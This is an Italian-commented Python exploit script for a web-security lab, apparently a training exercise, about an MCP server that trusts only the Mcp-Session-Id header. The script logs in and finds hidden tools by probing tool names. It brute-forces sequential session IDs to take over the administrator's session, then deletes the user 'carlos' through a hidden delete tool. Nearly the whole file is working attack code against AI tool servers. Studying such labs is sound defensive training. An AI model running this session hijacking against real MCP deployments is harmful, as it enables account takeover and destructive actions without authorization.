#!/usr/bin/env python3
"""
LAB 5 — MCP session ID used for authentication

Obiettivo: eliminare l'utente carlos sfruttando session ID sequenziali e prevedibili.

Vulnerabilità: il server verifica il token solo durante initialize e si affida esclusivamente all'header
Mcp-Session-Id per le richieste successive. Essendo gli identificativi di sessione sequenziali,
è possibile individuare quello di un altro utente senza possederne le credenziali.

Uso:
    python lab5_session_id_auth.py https://<ID>.web-security-academy.net
    (opzione --range N: quanti ID verificare sotto il proprio, default 100)
"""

import argparse
import json
import re

import requests

MCP_HEADERS = {
    "Content-Type": "application/json",
    "Accept": "application/json, text/event-stream",
}


def parse_mcp(resp):
    """Estrae il payload JSON-RPC dalla risposta (JSON o SSE)."""
    text = resp.text
    data_lines = [l[5:].strip() for l in text.splitlines() if l.startswith("data:")]
    payload = data_lines[-1] if data_lines else text
    try:
        return json.loads(payload)
    except ValueError:
        return {"_raw": text}


def mcp(session, base, body, auth=None, sid=None):
    """Invia una richiesta JSON-RPC all'endpoint /mcp con eventuali header Authorization e Mcp-Session-Id."""
    headers = dict(MCP_HEADERS)
    if auth is not None:
        headers["Authorization"] = "Bearer " + auth
    if sid is not None:
        headers["Mcp-Session-Id"] = str(sid)
    resp = session.post(base + "/mcp", headers=headers, data=json.dumps(body))
    return resp, parse_mcp(resp)


def tool_text(parsed):
    """Restituisce il testo dei contenuti o l'errore JSON-RPC."""
    res = parsed.get("result")
    if res and "content" in res:
        return "\n".join(c.get("text", "") for c in res["content"])
    return json.dumps(parsed.get("error", parsed))


def web_login(session, base, username, password):
    """Esegue l'autenticazione web gestendo il token CSRF."""
    page = session.get(base + "/login").text
    m = re.search(r'name="csrf" value="([^"]+)"', page)
    if not m:
        raise RuntimeError("Token CSRF non trovato nella pagina di login")
    data = {"csrf": m.group(1), "username": username, "password": password}
    return session.post(base + "/login", data=data)


def read_api_key(session, base):
    """Estrae la API key dalla pagina /my-account dell'utente autenticato."""
    acct = session.get(base + "/my-account").text
    m = re.search(r"API Key is:\s*([A-Za-z0-9]{20,})", acct)
    if not m:
        raise RuntimeError("API key non trovata su /my-account (login fallito?)")
    return m.group(1)


def lab_status(session, base):
    """Verifica lo stato del laboratorio ('solved', 'notsolved', 'unknown')."""
    home = session.get(base + "/").text
    m = re.search(r"widgetcontainer-lab-status is-(solved|notsolved)", home)
    return m.group(1) if m else "unknown"


def rpc_initialize(rid=1):
    return {
        "jsonrpc": "2.0",
        "id": rid,
        "method": "initialize",
        "params": {
            "protocolVersion": "2025-06-18",
            "capabilities": {},
            "clientInfo": {"name": "demo-exploit", "version": "1.0"},
        },
    }


def rpc_tools_list(rid=2):
    return {"jsonrpc": "2.0", "id": rid, "method": "tools/list", "params": {}}


def rpc_tools_call(name, arguments, rid=3):
    return {
        "jsonrpc": "2.0",
        "id": rid,
        "method": "tools/call",
        "params": {"name": name, "arguments": arguments},
    }


def describe_tools(tools):
    """Rappresentazione leggibile di nome/descrizione/parametri di ogni tool, per debug."""
    lines = []
    for t in tools:
        params = sorted((t.get("inputSchema") or {}).get("properties", {}).keys())
        lines.append(
            f"      - {t.get('name')!r}: {t.get('description', '')!r} params={params}"
        )
    return "\n".join(lines) if lines else "      (nessun tool nella lista)"


def find_tool(tools, keywords, required_params=None, any_of_params=None):
    """Individua il tool più adatto cercando le keyword nel nome/descrizione e
    verificando (se richiesto) i parametri dello schema, invece di fare
    affidamento su un nome di tool hardcoded.

    tools: lista di oggetti tool da tools/list (ognuno con name/description/inputSchema).
    keywords: termini (case-insensitive) da cercare in nome e descrizione.
    required_params: parametri che lo schema del tool DEVE esporre tutti.
    any_of_params: gruppi di nomi alternativi di cui lo schema deve avere almeno
        un membro per gruppo (es. [["username", "user", "account_id"]]), utile
        quando non si conosce il nome esatto del parametro.
    """
    keywords = [k.lower() for k in keywords]
    required_params = required_params or []
    any_of_params = any_of_params or []
    candidates = []
    for t in tools:
        name = (t.get("name") or "").lower()
        desc = (t.get("description") or "").lower()
        schema_params = set(
            (t.get("inputSchema") or {}).get("properties", {}).keys()
        )
        if required_params and not set(required_params).issubset(schema_params):
            continue
        if any_of_params and not all(
            schema_params & set(group) for group in any_of_params
        ):
            continue
        score = sum(2 for kw in keywords if kw in name) + sum(
            1 for kw in keywords if kw in desc
        )
        if score > 0 or (not keywords and (required_params or any_of_params)):
            candidates.append((score, t["name"]))
    if not candidates:
        raise RuntimeError(
            f"Nessun tool trovato per keyword={keywords} required_params={required_params} "
            f"any_of_params={any_of_params}.\n"
            f"    Tool disponibili ({len(tools)}):\n{describe_tools(tools)}"
        )
    candidates.sort(key=lambda c: c[0], reverse=True)
    best_score = candidates[0][0]
    best = sorted(name for score, name in candidates if score == best_score)
    if len(best) > 1:
        print(f"    [!] Più tool candidati a pari punteggio: {best} -> uso '{best[0]}'")
    return best[0]


def extract_tool_names(text):
    """Estrae identificatori snake_case plausibili (nomi di tool) da un testo
    libero, come il campo 'instructions' restituito da initialize. Serve per i
    tool volutamente nascosti da tools/list (vedi Lab 3: 'hidden tools are not
    restricted tools') ma comunque richiamabili per nome con tools/call."""
    return set(re.findall(r"\b[a-z][a-z0-9]*(?:_[a-z0-9]+)+\b", text or ""))


def error_signature(parsed, probed_name):
    """Forma strutturale (tipo di errore, codice JSON-RPC, messaggio con il nome
    del tool rimosso) di una risposta tools/call, per poterla confrontare con
    quella di un nome di tool sicuramente inesistente senza indovinare il testo
    esatto usato da QUESTO server per dire 'tool sconosciuto'."""
    err = parsed.get("error")
    result = parsed.get("result")
    if err:
        kind, code = "error", err.get("code")
        msg = (err.get("message") or "").lower().replace(probed_name.lower(), "<tool>")
    elif result and result.get("isError"):
        kind, code = "isError", None
        msg = tool_text(parsed).lower().replace(probed_name.lower(), "<tool>")
    else:
        kind, code, msg = "ok", None, ""
    return (kind, code, msg)


def get_unknown_tool_baseline(session, base, sid):
    """Chiama un nome di tool sicuramente inventato per scoprire dal vivo, su
    QUESTO server, come si presenta la risposta 'tool sconosciuto' — invece di
    assumere un testo fisso come 'not found' (che darebbe falsi positivi: un
    tool esistente ma chiamato su un utente inesistente può rispondere anch'esso
    con qualcosa tipo 'User not found')."""
    bogus_name = "definitely_not_a_real_tool_zzz123"
    _, parsed = mcp(session, base, rpc_tools_call(bogus_name, {}, rid=98), sid=sid)
    return error_signature(parsed, bogus_name)


def probe_tool_exists(session, base, sid, name, baseline, probe_args=None):
    """Prova a chiamare 'name' con argomenti minimi (mai per eseguire l'azione
    reale) e confronta la forma della risposta con la baseline 'tool
    sconosciuto': se è identica, il tool non esiste; se è diversa (es. errore
    sul parametro, o nessun errore), il server lo ha riconosciuto -> esiste."""
    _, parsed = mcp(session, base, rpc_tools_call(name, probe_args or {}, rid=99), sid=sid)
    return error_signature(parsed, name) != baseline


def find_tool_or_hidden(
    tools,
    instructions,
    keywords,
    required_params=None,
    any_of_params=None,
    probe=None,
    known_candidates=None,
):
    """Come find_tool, ma se nessun tool esposto da tools/list combacia prova,
    in ordine: (1) un nome nascosto citato nel testo di 'instructions' di
    initialize; (2) se instructions non aiuta (es. vuoto, come qui) e viene
    fornita una funzione 'probe' più una lista di candidati plausibili,
    verifica dal vivo — senza eseguire l'azione reale — se uno di quei nomi
    esiste davvero sul server, invece di chiamarlo alla cieca.
    """
    try:
        return find_tool(tools, keywords, required_params, any_of_params)
    except RuntimeError as exc:
        visible_names = {t.get("name") for t in tools}

        hidden_names = extract_tool_names(instructions) - visible_names
        scored = sorted(
            hidden_names,
            key=lambda n: sum(2 for kw in keywords if kw in n.lower()),
            reverse=True,
        )
        scored = [n for n in scored if any(kw in n.lower() for kw in keywords)]
        if scored:
            print(
                f"    [!] Tool non esposto da tools/list (nascosto): uso '{scored[0]}' "
                f"trovato nelle instructions di initialize: {instructions!r}"
            )
            return scored[0]

        if probe and known_candidates:
            for name in known_candidates:
                if name in visible_names:
                    continue
                if probe(name):
                    print(
                        f"    [!] instructions vuote/inutili: verificato dal vivo (probe "
                        f"non distruttiva) che il tool nascosto '{name}' esiste -> lo uso"
                    )
                    return name

        raise RuntimeError(
            f"{exc}\n    Nessun nome plausibile nelle instructions di initialize "
            f"({instructions!r}) né tra i candidati noti verificati dal vivo."
        ) from exc


def list_tools(session, base, api_key, sid):
    """Recupera la lista dei tool provando prima solo la sessione (il modello di
    fiducia di questo lab), poi come fallback sessione+token e solo token, così
    un'eventuale richiesta rifiutata non lascia silenziosamente una lista vuota."""
    attempts = [
        ("sid", {"sid": sid}),
        ("sid+auth", {"sid": sid, "auth": api_key}),
        ("auth", {"auth": api_key}),
    ]
    last_raw = None
    for label, kwargs in attempts:
        resp, parsed = mcp(session, base, rpc_tools_list(), **kwargs)
        tools = parsed.get("result", {}).get("tools", [])
        if tools:
            return tools
        last_raw = (label, resp.status_code, parsed)
    label, status, parsed = last_raw
    print(
        f"    [!] tools/list non ha restituito tool (ultimo tentativo: {label}, "
        f"HTTP {status}): {json.dumps(parsed)[:300]}"
    )
    return []


def account_username(session, base, sid, account_tool):
    """Recupera lo username associato a un Mcp-Session-Id tramite il tool 'account
    details' individuato dinamicamente, oppure None."""
    resp, parsed = mcp(
        session, base, rpc_tools_call(account_tool, {}, rid=9), sid=sid
    )
    if resp.status_code != 200:
        return None
    try:
        return json.loads(tool_text(parsed)).get("username")
    except (ValueError, AttributeError):
        return None


def main():
    ap = argparse.ArgumentParser(description="Exploit Lab 5 - session ID auth")
    ap.add_argument("url", help="URL base del lab")
    ap.add_argument("--user", default="wiener")
    ap.add_argument("--password", default="peter")
    ap.add_argument(
        "--range",
        type=int,
        default=100,
        help="quanti ID provare sotto il proprio (default 100)",
    )
    args = ap.parse_args()
    base = args.url.rstrip("/")

    s = requests.Session()

    # Passo 1: autenticazione web, recupero API key e inizializzazione della sessione MCP.
    print("[*] Login web come", args.user, "...")
    web_login(s, base, args.user, args.password)
    api_key = read_api_key(s, base)

    resp, init_parsed = mcp(s, base, rpc_initialize(), auth=api_key)
    my_sid = resp.headers.get("Mcp-Session-Id")
    if my_sid is None:
        print("[!] Il server non ha restituito Mcp-Session-Id.")
        return
    my_sid = int(my_sid)
    print(
        f"    La nostra Mcp-Session-Id: {my_sid}  (numero sequenziale -> prevedibile)"
    )
    instructions = init_parsed.get("result", {}).get("instructions", "")
    if instructions:
        print(f"    instructions di initialize: {instructions!r}")

    # Passo 1bis: enumerazione dei tool ed individuazione dinamica di quelli serviti
    # (account details e delete user), senza nomi hardcoded. Un account cliente
    # normale non vede "delete_user" in tools/list (è un tool riservato allo
    # staff, nascosto ma non protetto — vedi Lab 3): se non compare tra i tool
    # visibili, lo si cerca tra i nomi citati nelle instructions di initialize.
    tools = list_tools(s, base, api_key, my_sid)
    print(f"    tool esposti: {[t['name'] for t in tools]}")
    # Il tool "account details" non richiede parametri (restituisce l'identità
    # legata alla sessione corrente), quindi qui si cerca solo per keyword.
    # Keyword tenute specifiche (niente "user"/"me" generici) per non confondersi
    # con il tool di delete, che contiene "user" nel nome.
    account_tool = find_tool_or_hidden(
        tools, instructions, ["account", "profile", "whoami", "detail", "info"]
    )
    # Candidati noti dal nostro stesso report (lab 1-4 sullo stesso server
    # "shop-mcp"): usati solo come lista da VERIFICARE dal vivo con una probe
    # non distruttiva quando tools/list e le instructions non bastano, mai
    # chiamati alla cieca.
    known_delete_candidates = [
        "delete_user", "remove_user", "delete_customer", "remove_customer",
        "ban_user", "delete_account",
    ]
    unknown_baseline = get_unknown_tool_baseline(s, base, my_sid)
    delete_tool = find_tool_or_hidden(
        tools,
        instructions,
        ["delete", "remove", "ban", "user", "account"],
        any_of_params=[["username", "user", "account_id", "id"]],
        # Niente argomenti vuoti: se "username" fosse opzionale con default
        # "il proprio account" (come update_email nel Lab 2), una probe con {}
        # rischierebbe di cancellare per sbaglio l'account con cui si è loggati.
        # Si passa quindi un nome utente chiaramente inesistente: se il tool
        # esiste ma l'utente non c'è, l'errore resta "utente non trovato" e
        # non tocca nessun account reale.
        probe=lambda name: probe_tool_exists(
            s, base, my_sid, name, unknown_baseline,
            probe_args={"username": "__probe_nonexistent_user__"},
        ),
        known_candidates=known_delete_candidates,
    )
    print(f"    tool individuati: account='{account_tool}' delete='{delete_tool}'")

    # Passo 2: verifica dell'autenticazione basata sul solo Mcp-Session-Id.
    print(
        f"\n[*] Verifica auth-solo-sessione ({account_tool} senza Authorization):"
    )
    me = account_username(s, base, my_sid, account_tool)
    bogus = account_username(s, base, 100000, account_tool)
    print(
        f"    nostra session ID  -> utente: {me}   (il server si fida della sola sessione)"
    )
    print(f"    session ID fasulla -> utente: {bogus} (sessione non valida)")

    # Passo 3: ricerca a ritroso del session ID associato all'amministratore.
    print(f"\n[*] Fuzzing delle session ID da {my_sid - 1} a {my_sid - args.range} ...")
    admin_sid = None
    for sid in range(my_sid - 1, my_sid - args.range - 1, -1):
        user = account_username(s, base, sid, account_tool)
        if user and user != args.user:
            print(f"    sessione attiva {sid} -> {user}")
        if user == "administrator":
            admin_sid = sid
            break

    if admin_sid is None:
        print("[!] Nessuna sessione 'administrator' trovata — aumenta --range.")
        return
    print(f"[+] Trovata la session ID dell'amministratore: {admin_sid}")

    # Passo 4: rimozione dell'utente target utilizzando il session ID individuato.
    print(
        f"\n[*] {delete_tool}(carlos) con Mcp-Session-Id={admin_sid} e NESSUN Authorization ..."
    )
    _, res = mcp(
        s,
        base,
        rpc_tools_call(delete_tool, {"username": "carlos"}, rid=4),
        sid=admin_sid,
    )
    print(f"    risposta del tool: {tool_text(res)}")

    status = lab_status(s, base)
    print(f"[+] Stato del lab: {status}")
    if status == "solved":
        print(
            "\n==> LAB 5 RISOLTO: carlos eliminato impersonando l'admin via session ID."
        )
    else:
        print("\n[!] Lab non ancora 'solved' — verifica manualmente.")


if __name__ == "__main__":
    main()